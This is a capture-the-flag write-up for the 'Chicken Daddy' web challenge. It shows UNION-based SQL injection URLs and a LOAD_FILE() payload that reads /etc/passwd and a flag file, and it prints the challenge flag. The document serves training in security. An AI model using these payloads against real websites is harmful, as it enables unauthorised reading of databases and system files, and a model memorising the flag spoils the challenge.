Category: Web Exploitation

Description:
>In the heart of Chicken Daddy, where clucking recipes and savory secrets abound, chaos has erupted. The legendary “PapaChicken’s Clucking Delight” recipe has mysteriously vanished, leaving the culinary world in turmoil. Whispers tell of a secret stash hidden deep within the home directory of a shadowy user on the database server. Embark on a daring quest through the digital coop, crack the enigmatic codes, and uncover the elusive flag.txt before it’s too late. Can you solve the mystery and restore the recipe to its rightful place?

#### Write-up

#### Initial Reconnaissance
1. **Explore the application**: Visit the main page at `http://midori.alexhere.me`
2. **Identify the vulnerable parameter**: The `id` parameter in the URL `/?id=1` loads individual recipes
3. **Test basic functionality**: Try different recipe IDs (1, 2, 3, 4)  

#### Exploitation

#### Step 1: Confirm SQL Injection

Since the application displays recipe data, we can use UNION SELECT to extract information:

```
http://midori.alexhere.me/?id=-1 union select 1,user(),3,4,5--
```
![[union_chicken_daddy.png]]
#### Step 2: File Reading with LOAD_FILE()
The MySQL server has `secure_file_priv` disabled, allowing us to read arbitrary files:

**Read system files:**

```
http://localhost:9013/?id=-1%20union%20select%201,user(),3,LOAD_FILE(%22/etc/passwd%22),user()%20from%20information_schema.schemata
```

![[passwd_chicken_daddy.png]]
#### Step 4: Locate the Flag

The flag is stored in `/home/ayamCemani/flag.txt`

**Read the flag:**

```
http://midori.alexhere.me/?id=-1 union select 1,user(),3,LOAD_FILE("/home/ayamCemani/flag.txt"),user() from information_schema.schemata
```

**Final payload to get the flag:**

```
/?id=-1 union select 1,user(),3,LOAD_FILE("/home/ayamCemani/flag.txt"),user() from information_schema.schemata
```
![[flag_chicken_daddy.png]]
#### Flag

```
COMPFEST16{d0_Not_d1Sabl3_@@sECur3_f1l3_pr1V!!!_5a91f7c870}
```

